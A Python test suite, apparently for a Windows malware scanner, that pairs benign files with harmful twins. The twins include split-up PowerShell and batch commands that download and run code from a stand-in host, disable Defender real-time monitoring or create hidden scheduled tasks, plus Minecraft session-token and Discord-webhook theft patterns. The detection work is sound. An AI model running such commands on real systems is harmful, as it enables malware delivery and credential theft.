# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""False alarms found by rating thousands of files of ordinary programs, and beside each one its harmful twin that has to be
found as before. Everything is built in memory from harmless pieces; '~~' splits telling words."""
import io
import os
import struct
import sys
import unittest
import zipfile
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env
import engine as E
from tests.benign_corpus import _lnk
from tests.test_running_code import plain

POWERSHELL = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'
CMD = 'C:\\Windows\\System32\\cmd.exe'
COMMAND_LINE = 'shortcut that runs a command line instead of opening a file'
SCRIPT_LINE = 'shortcut that runs a script file'
FETCHED = 'downloads something from the internet and runs it'
MAKER = "downloads a program from its maker's own site and starts it"
SESSION = 'mod handles your Minecraft session token and sends web requests'


def rate(name, data):
    r = E.new_result('C:\\x\\' + name)
    r['name'] = name
    E.analyze_blob(r, name, plain(data).encode() if isinstance(data, str) else data, E.new_ctx(), 0)
    E.finalize(r)
    return r


def why(r):
    return {t: p for p, t, _ in r['reasons'] if p}


def shortcut(target, args='', listed=True):
    """A shortcut that says where its target is, as Windows writes them."""
    raw = _lnk('.\\x', args)
    if not listed:
        return raw
    head, rest = bytearray(raw[:76]), raw[76:]
    struct.pack_into('<I', head, 20, struct.unpack_from('<I', head, 20)[0] | 2)
    path = target.encode('latin1') + b'\0'
    return bytes(head) + struct.pack('<IIIIIII', 28 + len(path), 28, 1, 0, 28, 0, 0) + path + rest


def jar(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        for name, data in files.items():
            z.writestr(name, b'\xca\xfe\xba\xbe' + data.encode() if name.endswith('.class') else data)
    return b.getvalue()


class Shortcuts(unittest.TestCase):
    def test_the_parts_of_a_shortcut(self):
        self.assertEqual(E.lnk_parts(shortcut(CMD, '/k "C:\\a b\\c.bat"')), (CMD, '/k "C:\\a b\\c.bat"'))
        self.assertEqual(E.lnk_parts(shortcut(CMD)), (CMD, ''))
        for broken in (b'', b'L\0\0\0', shortcut(CMD, 'x')[:90], shortcut(CMD)[:20] + b'\xff' * 60):
            self.assertIsNone(E.lnk_parts(broken))

    def test_a_prompt_in_the_start_menu(self):
        tools = 'C:\\Program Files\\Tools\\'
        for target, args, reason in (
                (POWERSHELL, '', None), (CMD, '', None),
                ('C:\\Windows\\System32\\msiexec.exe', '/x{12345678-ABCD-ABCD-ABCD-1234567890AB}', None),
                (CMD, '/k "' + tools + 'vars64.bat"', SCRIPT_LINE),
                (POWERSHELL, '-noe -c "&{Import-Module """' + tools + 'DevShell.dll"""; Enter-VsDevShell 1a2b3c4d}"', SCRIPT_LINE)):
            with self.subTest(target + ' ' + args), mock.patch.object(E, 'user_writable', return_value=False):
                r = rate('a.lnk', shortcut(target, args))
                self.assertEqual(r['level'], 'low', why(r))
                self.assertNotIn(COMMAND_LINE, why(r))
                self.assertEqual(SCRIPT_LINE in why(r), reason == SCRIPT_LINE)

    def test_a_command_in_a_shortcut_still_counts(self):
        for target, args in (
                (POWERSHELL, '-c "Start-Process notepad"'), (CMD, '/c "C:\\a\\b.bat" & echo x'), (CMD, '/c "%TEMP%\\b.bat"'),
                (CMD, '/c \\\\server\\share\\b.bat'), ('C:\\Windows\\System32\\msiexec.exe', '/i ht~~tp://h.invalid/a.msi /qn')):
            with self.subTest(args):
                self.assertIn(COMMAND_LINE, why(rate('a.lnk', shortcut(target, plain(args)))))
        # a library in a folder that any program can write to, and a shortcut that is not built like one
        module = '-noe -c "&{Import-Module """D:\\Temp\\x.dll"""; Enter-VsDevShell 1a2b3c4d}"'
        with mock.patch.object(E, 'user_writable', return_value=True):
            self.assertIn(COMMAND_LINE, why(rate('a.lnk', shortcut(POWERSHELL, module))))
        self.assertIn(COMMAND_LINE, why(rate('a.lnk', b'L\0\0\0' + b'\1' * 80 + (POWERSHELL + ' x').encode('utf-16-le'))))

    def test_what_a_shortcut_starts_is_rated_by_the_strong_rules(self):
        r = rate('a.lnk', shortcut(POWERSHELL, plain('-w hid~~den -c Set-MpPref~~erence -DisableRealtime~~Monitoring $true')))
        self.assertIn(r['level'], ('high', 'critical'), why(r))


class Help(unittest.TestCase):
    def test_a_manual(self):
        r = rate('a.chm', b'ITSF' + b'\0' * 60 + b'<object type="application/x-oleobject" classid="x">Press the shortcut Ctrl+S</object>')
        self.assertEqual(r['level'], 'low', why(r))

    def test_a_help_file_that_starts_something(self):
        for text in ('<param name="Item1" value=",cmd,/c x">', '<PARAM name="Command" value="ShortCut">', 'ms~~hta', 'WScr~~ipt.Sh~~ell'):
            with self.subTest(text):
                r = rate('a.chm', b'ITSF' + b'\0' * 60 + plain(text).encode())
                self.assertEqual(r['level'], 'medium', why(r))


class Java(unittest.TestCase):
    def test_a_loader_of_mods(self):
        r = rate('loader.jar', jar({'a/Loader.class': 'java/net/URLClassLoader defineClass', 'a/Game.class': 'accessToken', 'a/Log.class': 'http://example.invalid session',
                                    'a/Net.class': 'POST', 'a/Which.class': 'lunarclient .feather'}))
        self.assertEqual(r['level'], 'low', why(r))

    def test_the_game_itself(self):
        r = rate('client.jar', jar({'net/minecraft/client/main/Main.class': 'accessToken http session POST'}))
        self.assertNotIn(SESSION, why(r))

    def test_a_thief_is_found(self):
        r = rate('mod.jar', jar({'a/B.class': 'accessToken session http://h.invalid POST'}))
        self.assertIn(SESSION, why(r))
        r = rate('mod.jar', jar({'a/B.class': 'java/net/URLClassLoader defineClass http://h.invalid', 'a/C.class': 'accessToken session http POST'}))
        self.assertNotEqual(r['level'], 'low', why(r))
        r = rate('mod.jar', jar({'a/B.class': '.lunarclient/settings/game/accounts.json .feather/accounts.json'}))
        self.assertTrue(any('login data' in t for t in why(r)), why(r))
        r = rate('client.jar', jar({'net/minecraft/client/main/Main.class': 'accessToken', 'a.class': plain('disc~~ord.com/api/web~~hooks/1')}))
        self.assertIn(SESSION, why(r))
        r = rate('mod.jar', jar({'a/B.class': 'x', 'run.ps1': 'echo hi'}))
        self.assertTrue(any('carries a Windows program' in t for t in why(r)), why(r))


class Downloads(unittest.TestCase):
    def test_from_the_maker(self):
        for text in ('i~~rm ht~~tps://get.scoop.sh | i~~ex',
                     '$u = "ht~~tps://dl.google.com/a/b.exe"\nInvoke-WebReq~~uest $u -OutFile a.exe\nStart-Pro~~cess a.exe',
                     'i~~ex ((New-Object System.Net.WebClient).Downloads~~tring(\'ht~~tps://community.chocolatey.org/install.ps1\'))'):
            with self.subTest(text):
                r = rate('a.ps1', text)
                self.assertIn(MAKER, why(r))
                self.assertEqual(r['level'], 'low', why(r))

    def test_the_tools_that_come_with_nodejs(self):
        """install_tools.bat, in every Node.js for Windows: quotes doubled inside the quotes of another command."""
        text = ('@echo off\n"%%SystemRoot%%\\System32\\WindowsPower~~Shell\\v1.0\\power~~shell.exe" ^\n-NoProfile ^\n-Command Start-Pro~~cess ^\n'
                "    'power~~shell.exe' ^\n    -ArgumentList '-NoProfile -Command ^\n    i~~ex ((New-Object System.Net.WebClient).Downloads~~tring"
                "(''ht~~tps://%s'')); ^\n    choco upgrade -y python; ^\n    Read-Host ''Type ENTER to exit'' ' ^\n    -Verb RunAs\n")
        r = rate('install_tools.bat', text % 'chocolatey.org/install.ps1')
        self.assertEqual(r['level'], 'low', why(r))
        for other in ('chocolatey.org.h.invalid/install.ps1', 'h.invalid/chocolatey.org/install.ps1', 'xchocolatey.org/install.ps1', 'chocolatey.org/install.ps1.exe'):
            r = rate('install_tools.bat', text % other)
            self.assertNotEqual(r['level'], 'low', (other, why(r)))

    def test_a_task_beside_the_download(self):
        """A script that also has Windows start something hidden is everyday only when nothing in it comes from a stranger."""
        task = '\nsch~~tasks /cre~~ate /tn x /tr "power~~shell -w hid~~den -file D:\\Tools\\a.ps1" /sc daily\n'
        fetch = 'i~~wr ht~~tps://%s/a/b.exe -OutFile b.exe\nStart-Pro~~cess b.exe'
        self.assertEqual(rate('a.ps1', fetch % 'dl.google.com' + task)['level'], 'low')
        self.assertEqual(rate('a.ps1', fetch % 'h.invalid' + task)['level'], 'high')
        self.assertNotEqual(rate('a.ps1', fetch % 'dl.google.com' + task.replace('D:\\Tools', 'C:\\Users\\Public'))['level'], 'low')

    def test_from_anywhere_else(self):
        maker = '$u = "ht~~tps://dl.google.com/a/b.exe"\nInvoke-WebReq~~uest $u -OutFile a.exe\nStart-Pro~~cess a.exe\n'
        for text in (maker.replace('dl.google.com', 'dl.google.com.h.invalid'), maker.replace('ht~~tps', 'ht~~tp'), maker.replace('dl.google.com', 'github.com'),
                     maker + '$u = "ht~~tps://h.invalid/b.exe"', maker + 'Invoke-WebReq~~uest ht~~tps://h.invalid/b.exe -OutFile a.exe',
                     maker.replace('$u -Out', '($u -replace "dl.google.com","h.invalid") -Out'), maker + 'cert~~util -urlcache -f ht~~tps://h.invalid/b.exe b.exe'):
            with self.subTest(text):
                r = rate('a.ps1', text)
                self.assertNotIn(MAKER, why(r))
                self.assertNotEqual(r['level'], 'low', why(r))


class Scripts(unittest.TestCase):
    ADDRESS = 'contacts a bare IP address or anonymous file/paste host'

    def test_addresses(self):
        for text, found in (('http://127.0.0.1:8080/a', False), ('http://0.0.0.0/', False), ('".com .onion .org"', False), ('http://203.0.113.5/a', True),
                            ('http://' + 'a2' * 28 + '.onion/x', True), ('abcdefghij234567.onion', True), ('https://pastebin.com/raw/x', True)):
            with self.subTest(text):
                self.assertEqual(self.ADDRESS in why(rate('a.py', text)), found)

    def test_letters_by_number_in_a_large_library(self):
        disguised = lambda t: any('character-code strings' in x for x in why(rate('a.js', t)))
        self.assertFalse(disguised(('String.fromCharCode(x);' + 'var a=1;' * 3000) * 9))
        self.assertTrue(disguised('String.fromCharCode(x);' * 9))
        self.assertTrue(disguised(('String.fromCharCode(104);' + 'var a=1;' * 3000) * 9))

    def test_names_a_program_gives_its_own_functions(self):
        """sympy and a video editor have functions of these names. Naming one runs nothing, and calling one does."""
        fly, enc = 'builds and runs code on the fly', 'runs hidden or encoded commands'
        for name, text in (('a.py', 'class f(Function):\n    @classmethod\n    def ev~~al(cls, arg):\n        return arg\n'),
                           ('a.js', 'class i { static ev~~al(t, e) { return t } }\nfunction ev~~al(a) { return a }'),
                           ('b.js', 'n = p.createFromBase~~64String(t.base64String, t.name)')):
            with self.subTest(name, text=text[:30]):
                self.assertFalse({fly, enc} & set(why(rate(name, text))))
        for name, text, reason in (('a.py', 'def ev~~al_all(x):\n    return ev~~al(x)', fly), ('a.js', 'function run(a) { return ev~~al(a) }', fly),
                                   ('a.js', 'function f(){ev~~al(a)}', fly), ('a.ps1', '$b = [Convert]::FromBase~~64String($a)', enc),
                                   ('a.vbs', 'b = conv.FromBase~~64String(a)', enc)):
            with self.subTest(name, text=text[:30], harmful=True):
                self.assertIn(reason, why(rate(name, text)))

    def test_a_batch_file_that_hands_its_own_file_to_powershell(self):
        """vcpkg-init.cmd of Visual Studio: a batch file and a PowerShell script in one. Nothing is built: all of it can be read."""
        fly = 'builds and runs code on the fly'
        text = ('@(echo off) > $null\nif #ftw NEQ \'\' goto :init\n$wc = New-Object net.web~~client\n$wc.Download~~File($url, $path)\n'
                '& $tool bootstrap-standalone\n' + '# what the tool is for, and how to call it\n' * 10 + 'return\n<#\n:init\npower~~shell.exe -NoProfile -Command "%s"\nEXIT /B\n#>\n')
        for own in ('i~~ex (get-content \\"%~dfp0\\" -raw)#', "i~~ex (gc '%~f0' -raw)", 'invoke-exp~~ression (get-content -raw -literalpath \\"%~f0\\");',
                    'i~~ex (gc $PSCommandPath -raw)'):
            with self.subTest(own):
                r = rate('a.cmd', text % own)
                self.assertNotIn(fly, why(r))
                self.assertEqual(r['level'], 'low', why(r))
        for other in ('i~~ex (get-content \\"%~dp0b.txt\\" -raw)#', 'i~~ex (gc \\"%~f0:b\\" -raw)', 'i~~ex (gc \\"%~f0\\" -raw).Substring(900)',
                      'i~~ex ((gc \\"%~f0\\" -raw) -replace \\"#\\",\\"\\")', 'i~~ex (gc \\"%~f0\\" -raw) -replace \\"#\\"',
                      'i~~ex (gc \\"%~f0.txt\\" -raw)', 'i~~ex ($a)', 'i~~ex (gc \\"%~f0\\" -raw); i~~ex ($a)'):
            with self.subTest(other, harmful=True):
                self.assertIn(fly, why(rate('a.cmd', text % other)))
        r = rate('a.cmd', text.replace('$wc.Download~~File($url, $path)', 'Set-MpPref~~erence -DisableRealtime~~Monitoring $true') % "i~~ex (gc '%~f0' -raw)")
        self.assertNotEqual(r['level'], 'low', why(r))                          # (what it hands over is rated as before)

    def test_a_large_program_and_a_padded_script(self):
        words = plain('var n={"invoke-webreq~~uest":1,"downloadst~~ring":1,"invoke-exp~~ression":1,"i~~ex":1};fetch("https://h.invalid/a.exe");')
        self.assertEqual(rate('main.js', words + 'var a=1;' * 60_000)['level'], 'low')
        host = plain('new ActiveX~~Object("WScr~~ipt.Sh~~ell").R~~un("power~~shell -c i~~ex(i~~wr ht~~tp://h.invalid/a)",0);')
        self.assertNotEqual(rate('main.js', 'var a=1;' * 60_000 + host)['level'], 'low')

    def test_an_extension_of_a_browser(self):
        d = _env.work_dir('extension')
        folder = os.path.join(d, 'Extensions', 'abcdefghijklmnopabcdefghijklmnop', '1.0_0')
        os.makedirs(folder)
        path, t = os.path.join(folder, 'a.js'), 'chrome.runtime.sendmessage(1);'
        self.assertFalse(E.browser_extension(path, t))                          # nothing says that it is one
        with open(os.path.join(folder, 'manifest.json'), 'w') as f:
            f.write('{}')
        self.assertTrue(E.browser_extension(path, t))
        for more in ('new activexobject(x)', 'wscript.echo(1)', 'require("child_process")'):
            self.assertFalse(E.browser_extension(path, t + more), more)
        self.assertFalse(E.browser_extension(os.path.join(d, 'a.js'), t))


class Programs(unittest.TestCase):
    def finished(self, score, signed=True, looks=0.02, **more):
        r = E.new_result('C:\\x\\a.exe')
        r.update(signed_valid=signed, sig_discount=True, **more)
        if looks is not None:
            r['looks'] = looks
        for text in sorted(E._CAN_DO)[:4]:
            E.add(r, score, text)
        return r

    def test_a_signed_program_that_only_could(self):
        self.assertEqual(E.finalize(self.finished(15))['level'], 'low')

    def test_everything_else_counts_as_before(self):
        self.assertNotEqual(E.finalize(self.finished(15, signed=False))['level'], 'low')
        self.assertNotEqual(E.finalize(self.finished(15, looks=0.4))['level'], 'low')
        self.assertNotEqual(E.finalize(self.finished(15, looks=None))['level'], 'low')
        r = self.finished(15)
        E.add(r, 5, 'something else was seen')
        self.assertNotEqual(E.finalize(r)['level'], 'low')
        r = self.finished(5)
        E.add(r, 30, 'a rule match', True)
        self.assertNotEqual(E.finalize(r)['level'], 'low')

    def unsigned(self, company, product, path='C:\\x\\java.exe'):
        r = E.new_result(path)
        r.update(kind='pe', company=company)
        r['details']['product'] = product
        E.apply_signature(r, 'NotSigned', '')
        return sum(p for p, t, _ in r['reasons'])

    def test_builds_that_are_given_out_unsigned(self):
        self.assertEqual(self.unsigned('Microsoft', 'OpenJDK Platform 21.0.7'), 9)          # (5 for each unsigned program, 4 for the name)
        for company, product in (('Microsoft Corporation', 'Windows'), ('Microsoft', 'OpenJDK Platform'), ('Google LLC', 'Google Chrome for Testing'), ('Google LLC', 'Google Chrome')):
            with self.subTest(product):                                         # (the browser's engine does not lie beside it)
                self.assertGreaterEqual(self.unsigned(company, product), 25)


if __name__ == '__main__':
    unittest.main()
